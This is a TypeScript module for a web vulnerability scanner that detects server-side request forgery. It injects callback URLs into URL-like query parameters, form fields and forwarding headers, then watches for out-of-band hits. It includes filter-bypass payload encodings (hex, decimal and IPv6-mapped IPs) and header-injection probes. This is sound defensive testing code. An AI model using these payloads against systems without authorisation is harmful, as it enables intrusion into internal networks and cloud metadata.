import axios from 'axios';
import { DiscoveredPage } from '../../discovery/crawler';
import { CreateVulnerabilityInput } from '../../../db/models/vulnerability';
import { Scanner } from '../scannerRegistry';
import { CallbackServer, ensureCallbackServer } from '../../callback/callbackServer';
import { scanLogger } from '../../../config/logger';

// URL parameters that commonly trigger SSRF
const SSRF_PARAMS = [
  'url', 'uri', 'link', 'src', 'source', 'dest', 'destination',
  'redirect', 'redirect_url', 'redirect_uri', 'return', 'returnUrl',
  'callback', 'webhook', 'fetch', 'load', 'import', 'file',
  'path', 'template', 'page', 'view', 'resource', 'asset',
  'proxy', 'image', 'img', 'icon', 'avatar', 'thumb', 'thumbnail',
  'endpoint', 'api', 'target', 'host', 'domain', 'server',
  'next', 'forward', 'to', 'open', 'data',
];

// SSRF payload variants (try different URL formats to bypass filters)
function buildSsrfPayloads(callbackUrl: string): string[] {
  const url = new URL(callbackUrl);
  const host = url.host; // e.g. 127.0.0.1:8899
  const port = url.port;
  const ip   = url.hostname;

  return [
    callbackUrl,                                    // plain
    callbackUrl.replace('http://', 'HTTP://'),       // uppercase scheme
    `http://${ip}:${port}/TOKEN`,                   // direct IP
    `http://[::ffff:${ip}]:${port}/TOKEN`,          // IPv6 mapped
    `http://0x${ip.split('.').map(o => parseInt(o).toString(16).padStart(2,'0')).join('')}:${port}/TOKEN`, // hex IP
    `http://${ip.split('.').map(o => parseInt(o)).reduce((a,b)=>a*256+b)}/TOKEN`, // decimal IP
  ];
}

async function wait(ms: number): Promise<void> {
  return new Promise(r => setTimeout(r, ms));
}

export const ssrfScanner: Scanner = {
  name: 'ssrf',

  async run(page: DiscoveredPage): Promise<CreateVulnerabilityInput[]> {
    const findings: CreateVulnerabilityInput[] = [];

    // Start callback server
    let callbackBaseUrl: string;
    try {
      callbackBaseUrl = await ensureCallbackServer();
    } catch (err) {
      scanLogger.warn({ err }, 'Could not start callback server — SSRF scan skipped');
      return findings;
    }

    const { CallbackServer: CS } = await import('../../callback/callbackServer');

    // ── 1. Test URL query parameters ──────────────────────────────────────────
    const ssrfParams = page.params.filter(p =>
      SSRF_PARAMS.some(sp => p.name.toLowerCase().includes(sp))
    );

    for (const param of ssrfParams) {
      // Create unique token for this test
      const token = CS.createToken(page.url.split('?')[0] ?? '', param.name, page.url, 'ssrf');
      const callbackUrl = `${callbackBaseUrl}/${token}`;

      // Try each payload variant
      for (const payload of buildSsrfPayloads(callbackUrl).slice(0, 1)) {
        const testPayload = payload.replace('/TOKEN', `/${token}`);
        try {
          const url = new URL(page.url);
          url.searchParams.set(param.name, testPayload);

          await axios.get(url.toString(), {
            timeout: 8_000,
            validateStatus: () => true,
            headers: { 'User-Agent': 'SecurityCopilot/1.0' },
            maxRedirects: 1,
          });

          // Wait for out-of-band callback
          await wait(1000);

          if (CS.hasHit(token)) {
            const hits = CS.getHits(token);
            findings.push({
              scanId: '',
              type: 'ssrf',
              severity: 'critical',
              title: `SSRF in parameter "${param.name}" — server made callback request`,
              rawEvidence: {
                url: url.toString(),
                parameter: param.name,
                payload: testPayload,
                callbackReceived: true,
                callbackFrom: hits[0]?.sourceIp,
                callbackAt: hits[0]?.receivedAt,
                detectionMethod: 'out-of-band-callback',
                impact: 'Server fetches arbitrary URLs — internal network access, cloud metadata, RCE possible',
              },
              cvssScore: 9.8,
              cweId: 'CWE-918',
            });
            break; // confirmed — move to next param
          }
        } catch { /* skip */ }
      }
    }

    // ── 2. Test form inputs ───────────────────────────────────────────────────
    for (const form of page.forms) {
      const ssrfInputs = form.inputs.filter(i =>
        SSRF_PARAMS.some(sp => i.name.toLowerCase().includes(sp))
      );

      for (const input of ssrfInputs) {
        const token = CS.createToken(form.action, input.name, page.url, 'ssrf');
        const callbackUrl = `${callbackBaseUrl}/${token}`;

        try {
          const formData: Record<string, string> = {};
          form.inputs.forEach(i => { formData[i.name] = 'test'; });
          formData[input.name] = callbackUrl;

          await axios({
            method: form.method.toLowerCase() as 'get' | 'post',
            url: form.action,
            ...(form.method === 'GET' ? { params: formData } : { data: new URLSearchParams(formData).toString() }),
            headers: { 'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': 'SecurityCopilot/1.0' },
            timeout: 8_000, validateStatus: () => true, maxRedirects: 1,
          });

          await wait(1000);

          if (CS.hasHit(token)) {
            const hits = CS.getHits(token);
            findings.push({
              scanId: '',
              type: 'ssrf',
              severity: 'critical',
              title: `SSRF in form field "${input.name}" — server made callback`,
              rawEvidence: {
                formAction: form.action,
                parameter: input.name,
                payload: callbackUrl,
                callbackReceived: true,
                callbackFrom: hits[0]?.sourceIp,
                detectionMethod: 'out-of-band-callback',
              },
              cvssScore: 9.8,
              cweId: 'CWE-918',
            });
          }
        } catch { /* skip */ }
      }
    }

    // ── 3. Header injection for SSRF ──────────────────────────────────────────
    // Some apps use X-Forwarded-Host, X-Original-URL etc for routing
    const headerPayloads = [
      'X-Forwarded-Host',
      'X-Forwarded-For',
      'X-Original-URL',
      'X-Rewrite-URL',
      'Host',
    ];

    const token = CS.createToken(page.url, 'header-injection', page.url, 'ssrf');
    const callbackUrl = `${callbackBaseUrl}/${token}`;

    for (const header of headerPayloads.slice(0, 2)) {
      try {
        const parsedHost = new URL(callbackUrl).host;
        await axios.get(page.url, {
          timeout: 6_000, validateStatus: () => true,
          headers: {
            'User-Agent': 'SecurityCopilot/1.0',
            [header]: parsedHost,
          },
        });
        await wait(800);
        if (CS.hasHit(token)) {
          findings.push({
            scanId: '',
            type: 'ssrf',
            severity: 'high',
            title: `SSRF via ${header} header injection`,
            rawEvidence: {
              url: page.url,
              header,
              payload: parsedHost,
              callbackReceived: true,
              detectionMethod: 'header-injection-oob',
            },
            cvssScore: 8.5,
            cweId: 'CWE-918',
          });
          break;
        }
      } catch { /* skip */ }
    }

    return findings;
  },
};
